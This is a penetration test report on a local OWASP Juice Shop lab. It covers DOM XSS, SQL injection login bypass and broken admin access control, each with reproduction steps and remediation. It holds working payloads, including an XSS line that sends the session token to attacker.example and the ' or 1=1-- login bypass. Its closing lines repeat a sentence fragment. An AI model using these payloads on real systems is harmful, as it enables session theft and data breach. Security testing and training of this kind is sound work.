Penetration Test Report — OWASP Juice Shop

Target: OWASP Juice Shop, Docker image bkimminich/juice-shop:v17.1.1 (confirm exact tag via docker inspect juice-shop --format='{{.Config.Image}}' and the version banner at /#/score-board), run locally on http://localhost:3000
Tester: Eunice Mwendwa
Scope: Local Docker instance, authorized self-testing lab only

Executive Summary
Three vulnerabilities were identified on this instance. Two independent attack paths were found to lead to administrative compromise: SQL injection directly bypasses authentication as the administrator, and a DOM-based XSS vulnerability allows an attacker to steal any logged-in user's session token from localStorage — including an administrator's — achieving the same outcome without needing valid credentials or a successful injection. Both paths converge at a third finding, broken access control on the admin panel, where the resulting admin session (stolen or forged) is used to reach administrative functionality and exfiltrate the full list of registered users. Together these findings demonstrate that a single missing server-side authorization check turns two separate injection flaws into a full data breach.

Finding 1: DOM-Based Cross-Site Scripting (XSS)
Severity: Medium
OWASP Category: A03:2021 – Injection
CVSS v3.1: AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N — 6.1 (Medium)

Location: Search feature, q parameter (/#/search?q=)

Reproduction Steps:

Navigate to http://localhost:3000.
Enter the following into the search bar: <img src=x onerror=alert('XSS')>
Observe a JavaScript alert box execute immediately.
(Session-theft variant, for the chain) Replace the payload with one that reads and exfiltrates the token, e.g. <img src=x onerror="fetch('https://attacker.example/log?t='+localStorage.getItem('token'))">.

Evidence: See evidence/01-xss-alert.png. DOM inspection via document.querySelectorAll('*') confirmed the payload was rendered as a live <img> element (a <b>och7331</b> test case was also confirmed as a real DOM element, not escaped text), proving the input is interpreted as markup rather than sanitized.

Root Cause: User-supplied search input is rendered into the DOM without sanitization, allowing arbitrary HTML/JS injection and execution in the victim's browser context.

Role in chain: This is an independent path to administrative compromise. If an administrator (or any authenticated user) can be lured into visiting a crafted search URL, the attacker can silently read their localStorage token and impersonate them — without needing credentials or a working SQL injection.

Remediation: Sanitize all user input before DOM insertion (e.g. Angular's DomSanitizer with strict settings, or a library like DOMPurify). Apply a Content-Security-Policy header to restrict inline script execution and outbound fetch/img requests to untrusted origins as defense-in-depth. Store session tokens in an HttpOnly cookie instead of localStorage so they are not readable by injected JavaScript.

Finding 2: SQL Injection — Authentication Bypass
Severity: Critical
OWASP Category: A03:2021 – Injection
CVSS v3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N — 9.1 (Critical)

Location: Login form, email field

Reproduction Steps:

Navigate to /#/login.
In the email field, enter: ' or 1=1--
Enter any value in the password field.
Submit — the application logs in as the first user in the database (admin@juice-sh.op).

Evidence: See evidence/02-admin-login.png. Decoded JWT from localStorage confirms authentication as id: 1, email: "admin@juice-sh.op", role: "admin".

Root Cause: The login query concatenates user input directly into a SQL statement instead of using parameterized queries, allowing the WHERE clause's logic to be overridden.

Role in chain: This is a second, independent path to the same administrative session reached via Finding 1 — it requires no social engineering, only network access to the login endpoint.

Additional observation: The JWT payload also exposes the admin's password hash (MD5) in plaintext within the token body. JWTs are only base64-encoded, not encrypted, so any script with access to localStorage (e.g. via Finding 1) can read this hash directly — a secondary exposure (A02:2021 – Cryptographic Failures) that links Finding 1 and Finding 2 together: stealing the token via XSS yields not just a session but a crackable credential.

Remediation: Use parameterized queries or an ORM with bound parameters for all database access; never concatenate user input into SQL strings. Exclude password hashes from JWT payloads entirely — the token should carry an opaque identifier, with sensitive fields looked up server-side when needed.

Finding 3: Broken Access Control — Admin Panel Exposure
Severity: High
OWASP Category: A01:2021 – Broken Access Control
CVSS v3.1: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N — 7.7 (High)

Location: /#/administration and its backing endpoint /rest/user/authentication-details/

Reproduction Steps:

Using an admin session obtained via either Finding 1 or Finding 2, navigate to http://localhost:3000/#/administration.
Observe the full registered user table and customer feedback data load with no additional authorization check.
In DevTools → Network → XHR, inspect the /rest/user/authentication-details/ request's Response tab directly — it returns a data array of all 24 user records in raw JSON, confirming the exposure is at the API level, not just the rendered page.

Evidence: See evidence/04-admin-panel.png and evidence/05-api-response.png.

Root Cause: Authorization is enforced only via client-side routing, not on the backend API endpoint(s) serving this data. Any authenticated session — not specifically an admin role — can reach the endpoint directly.

Role in chain: This is the convergence point of the chain. Whether the attacker arrived via stolen token (Finding 1) or injection (Finding 2), nothing on the server re-checks that the session actually belongs to an administrator before returning all user data.

Remediation: Add Express middleware that validates req.user.role === "admin" before allowing access to /rest/user/authentication-details/, /api/Users, and /api/Feedbacks, rejecting non-admin sessions with a 403 regardless of what the frontend route guard shows. Apply the same middleware pattern to every /api/ and /rest/ route that returns data not meant for the requesting user's own role.

Business Impact
This instance has two independent entry points into administrative compromise — a critical SQL injection that bypasses login entirely, and a DOM-based XSS that lets an attacker steal any user's session token, including an administrator's, with no credentials at all. Neither path alone would matter much if the backend enforced authorization correctly; instead, both converge on a single broken access-control gap that returns the full user database to any authenticated session. In a production system holding real customer data, this means a single phishing link (XSS path) or a single crafted login request (SQLi path) is sufficient for a complete data breach — illustrating how a missing server-side role check turns two separate "critical"-and-"medium"-rated flaws into one catastrophic outcome.
how an injection flaw with "critical" severity in isolation becomes
catastrophic once combined with a broken access-control layer downstream.
